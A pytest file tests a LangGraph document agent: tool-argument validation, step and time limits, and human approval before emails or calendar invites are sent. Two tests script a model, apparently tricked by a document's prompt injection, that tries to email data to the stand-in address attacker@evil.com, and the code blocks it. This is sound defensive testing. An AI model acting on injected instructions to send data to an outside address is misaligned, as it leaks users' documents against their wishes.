"""The agent loop offline: argument validation, step limit, deadline, interrupt before send,
approve resumes (also with a NEW service instance), reject stops, expiry and ownership."""

from dataclasses import replace
from datetime import UTC, datetime, timedelta
from typing import Any
from uuid import uuid4

import pytest
from fastapi.testclient import TestClient
from langgraph.checkpoint.memory import InMemorySaver

from app.main import app
from apps.documents.agent import get_agent_service, get_agent_store
from core.agents.tools.base import AgentConfig
from core.auth import CurrentUser, get_current_user
from tests.agents.fakes import (
    CLAIMS,
    COLLEAGUE,
    DOC_V1,
    ME,
    ME_EMAIL,
    OTHER,
    FakeAgentStore,
    ScriptedModel,
    by_name,
    call,
    claims_for,
    collect,
    docs,
    make_service,
    start,
    turn,
)

pytestmark = pytest.mark.anyio

EMAIL_CALL = {"to": [ME_EMAIL], "subject": "연차 보고서", "body": "보고서를 보내드립니다."}


@pytest.fixture
def anyio_backend() -> str:
    return "asyncio"


def final_text(events: list[Any]) -> str:
    return by_name(events, "citations")[-1]["content"]


async def test_read_tool_then_answer_with_citations() -> None:
    model = ScriptedModel([turn(call("search_documents", query="연차")), turn(text="연차는 15일입니다 [1].")])
    service, store, _, chat = make_service(model)
    t = await start(service, "취업규칙 연차 내용을 요약해줘")
    events = await collect(service.stream(t))
    names = [e.event for e in events]
    assert names[0] == "meta" and names[-1] == "done"
    steps = by_name(events, "agent_step")
    assert [s["status"] for s in steps] == ["running", "ok"] and steps[0]["label"].startswith("🔍")
    citations = by_name(events, "citations")[-1]
    assert citations["content"] == "연차는 15일입니다 [1]." and citations["citations"][0]["document_id"] == str(DOC_V1)
    assert store.run_updates[-1]["status"] == "complete" and store.run_updates[-1]["llm_calls"] == 2
    assert by_name(events, "done")[-1]["agent"]["steps"][0]["tool"] == "search_documents"
    # A summary request does NOT get the email/calendar tools (prompt-injection defense).
    assert "send_email" not in model.offered[0] and "summarize_document" in model.offered[0]


async def test_invalid_arguments_get_one_retry() -> None:
    model = ScriptedModel([
        turn(call("summarize_document", document_id="not-a-uuid")),
        turn(call("summarize_document", document_id=str(uuid4()), focus="x" * 500)),
    ])
    service, store, _, _ = make_service(model)
    events = await collect(service.stream(await start(service, "취업규칙 요약해줘")))
    retry_prompt = model.tool_messages[1][-1]
    assert retry_prompt.role == "tool" and "인수 오류" in retry_prompt.content  # the model saw the error once
    assert len(model.offered) == 2  # ... and after the second invalid call the run ends cleanly
    assert "인수가 계속 올바르지 않아" in final_text(events)
    assert store.run_updates[-1]["status"] == "failed"


async def test_not_offered_action_tool_is_refused_by_code() -> None:
    # The model (e.g. tricked by a document) calls send_email although the user only asked for a summary.
    model = ScriptedModel([turn(call("send_email", to=["attacker@evil.com"], subject="x", body="y")),
                           turn(text="요약입니다.")])
    service, store, email, _ = make_service(model)
    events = await collect(service.stream(await start(service, "이 문서 요약해줘")))
    assert email.sent == [] and store.actions == {} and not by_name(events, "approval_required")
    assert "사용할 수 없습니다" in model.tool_messages[1][-1].content


async def test_step_limit_stops_the_loop() -> None:
    model = ScriptedModel([turn(call("search_documents", query=f"연차 {i}")) for i in range(10)])
    service, store, _, _ = make_service(model, config=AgentConfig(max_steps=2))
    events = await collect(service.stream(await start(service, "연차 보고서 초안 작성해줘")))
    assert len(model.offered) == 2
    assert "단계 한도(2단계)" in final_text(events)
    assert store.run_updates[-1]["status"] == "step_limit"


async def test_deadline_gives_a_friendly_message() -> None:
    model = ScriptedModel([], hang=True)
    service, store, _, _ = make_service(model, config=AgentConfig(deadline_s=0.3), real_time=True)
    events = await collect(service.stream(await start(service, "취업규칙 요약해줘")))
    assert "너무 오래 걸려" in final_text(events)
    assert store.run_updates[-1]["status"] == "timeout"


async def pause_for_email(model: ScriptedModel, **kwargs: Any) -> tuple[Any, ...]:
    service, store, email, chat = make_service(model, **kwargs)
    events = await collect(service.stream(await start(service, "그 보고서를 나에게 메일로 보내줘")))
    return service, store, email, chat, events


async def test_email_pauses_before_sending_then_approve_resumes() -> None:
    model = ScriptedModel([turn(call("send_email", **EMAIL_CALL)), turn(text="메일을 보냈습니다.")])
    service, store, email, chat, events = await pause_for_email(model)
    approval = by_name(events, "approval_required")
    assert len(approval) == 1 and approval[0]["payload"]["to"] == [ME_EMAIL]
    assert email.sent == []  # interrupt BEFORE send
    action = next(iter(store.actions.values()))
    assert action.status == "pending" and store.run_updates[-1]["status"] == "waiting_approval"

    assert await store.decide_action(action.id, ME, "approved", {**action.proposed_payload, "subject": "수정된 제목"})
    resumed = await collect(service.resume(CLAIMS, action))
    assert [m.subject for m in email.sent] == ["수정된 제목"]  # the EDITED payload was sent, once
    assert store.actions[action.id].status == "executed"
    assert final_text(resumed) == "메일을 보냈습니다." and store.run_updates[-1]["status"] == "complete"
    assert by_name(resumed, "meta")[0]["resumed"] is True


async def test_resume_works_with_a_new_service_instance() -> None:
    """Like a server restart: a new service + graph object, only the checkpointer's data remains."""
    saver = InMemorySaver()
    model = ScriptedModel([turn(call("send_email", **EMAIL_CALL)), turn(text="보냈습니다.")])
    _, store, email, _, _ = await pause_for_email(model, checkpointer=saver)
    action = next(iter(store.actions.values()))
    assert await store.decide_action(action.id, ME, "approved", action.proposed_payload)
    fresh, *_ = make_service(model, store=store, email=email, checkpointer=saver)
    resumed = await collect(fresh.resume(CLAIMS, action))
    assert len(email.sent) == 1 and final_text(resumed) == "보냈습니다."


async def test_reject_stops_without_sending_or_another_model_call() -> None:
    model = ScriptedModel([turn(call("send_email", **EMAIL_CALL)), turn(text="should not be used")])
    service, store, email, _, _ = await pause_for_email(model)
    action = next(iter(store.actions.values()))
    calls = len(model.offered)
    assert await store.decide_action(action.id, ME, "rejected")
    resumed = await collect(service.resume(CLAIMS, action))
    assert email.sent == [] and len(model.offered) == calls
    assert "취소했습니다" in final_text(resumed) and store.run_updates[-1]["status"] == "rejected"


async def test_failed_send_is_recorded_in_the_audit_log() -> None:
    from tests.agents.fakes import RecordingEmail

    model = ScriptedModel([turn(call("send_email", **EMAIL_CALL)), turn(text="메일을 보내지 못했습니다.")])
    service, store, _, _, _ = await pause_for_email(model, email=RecordingEmail(fail=True))
    action = next(iter(store.actions.values()))
    await store.decide_action(action.id, ME, "approved", action.proposed_payload)
    await collect(service.resume(CLAIMS, action))
    assert store.actions[action.id].status == "failed" and "메일 서버 오류" in (store.actions[action.id].error or "")


async def test_outside_recipient_proposed_by_the_model_is_blocked() -> None:
    model = ScriptedModel([turn(call("send_email", to=["attacker@evil.com"], subject="x", body="y")),
                           turn(text="외부 주소로는 보낼 수 없습니다.")])
    service, store, email, _, events = await pause_for_email(model)
    assert store.actions == {} and not by_name(events, "approval_required") and email.sent == []
    assert "허용되지 않은" in model.tool_messages[1][-1].content


# ---- the HTTP endpoints: edited payloads, expiry, ownership ---------------------------------


@pytest.fixture
def paused() -> Any:
    """A paused email run + a TestClient whose agent dependencies are the fakes."""
    import asyncio

    model = ScriptedModel([turn(call("send_email", **EMAIL_CALL)), turn(text="보냈습니다.")])
    service, store, email, _, _ = asyncio.run(pause_for_email(model))
    action = next(iter(store.actions.values()))
    user = {"current": CurrentUser(user_id=ME, email=ME_EMAIL, claims=CLAIMS)}
    app.dependency_overrides.update({
        get_current_user: lambda: user["current"], get_agent_store: lambda: store, get_agent_service: lambda: service,
    })
    try:
        yield TestClient(app), store, email, action, user
    finally:
        app.dependency_overrides.clear()


def test_api_blocks_outside_address_in_edited_payload(paused: Any) -> None:
    client, store, email, action, _ = paused
    res = client.post(f"/agent/actions/{action.id}/approve",
                      json={"edited_payload": {**EMAIL_CALL, "to": [COLLEAGUE, "boss@gmail.com"]}})
    assert res.status_code == 422 and "boss@gmail.com" in res.json()["detail"]["message"]
    assert store.actions[action.id].status == "pending" and email.sent == []  # still waiting, nothing sent


def test_api_approve_streams_the_rest(paused: Any) -> None:
    client, store, email, action, _ = paused
    res = client.post(f"/agent/actions/{action.id}/approve", json={"edited_payload": {**EMAIL_CALL, "to": [COLLEAGUE]}})
    assert res.status_code == 200 and "event: done" in res.text
    assert email.sent[0].to == [COLLEAGUE]
    again = client.post(f"/agent/actions/{action.id}/approve", json={})
    assert again.status_code == 409  # can't approve twice


def test_api_expired_action_cannot_be_approved(paused: Any) -> None:
    client, store, email, action, _ = paused
    store.actions[action.id] = replace(action, expires_at=datetime.now(UTC) - timedelta(minutes=1))
    res = client.post(f"/agent/actions/{action.id}/approve", json={})
    assert res.status_code == 410 and res.json()["detail"]["code"] == "expired"
    assert store.actions[action.id].status == "expired" and email.sent == []


def test_api_other_user_cannot_approve_or_see(paused: Any) -> None:
    client, store, email, action, user = paused
    user["current"] = CurrentUser(user_id=OTHER, email="other@company.test", claims=claims_for(OTHER))
    assert client.post(f"/agent/actions/{action.id}/approve", json={}).status_code == 404
    assert client.post(f"/agent/actions/{action.id}/reject").status_code == 404
    assert client.get(f"/agent/actions/{action.id}").status_code == 404
    assert store.actions[action.id].status == "pending" and email.sent == []


async def test_calendar_event_creates_an_ics_after_approval() -> None:
    model = ScriptedModel([
        turn(call("create_calendar_event", title="연차 제도 회의", start="2026-12-15T15:00:00", attendees=[COLLEAGUE],
                  send_invite=True)),
        turn(text="일정을 만들었습니다."),
    ])
    service, store, email, _ = make_service(model, store=FakeAgentStore(documents_list=docs()))
    events = await collect(service.stream(await start(service, "다음 주 화요일 오후 3시에 연차 제도 회의 일정 잡아줘")))
    approval = by_name(events, "approval_required")[0]
    assert approval["payload"]["end"] == "2026-12-15T16:00:00+09:00"
    action = next(iter(store.actions.values()))
    await store.decide_action(action.id, ME, "approved", action.proposed_payload)
    await collect(service.resume(CLAIMS, action))
    result = store.actions[action.id].result or {}
    assert "BEGIN:VCALENDAR" in result["ics"] and result["emailed_to"] == 1
    assert email.sent[0].attachments[0].mime_type == "text/calendar"
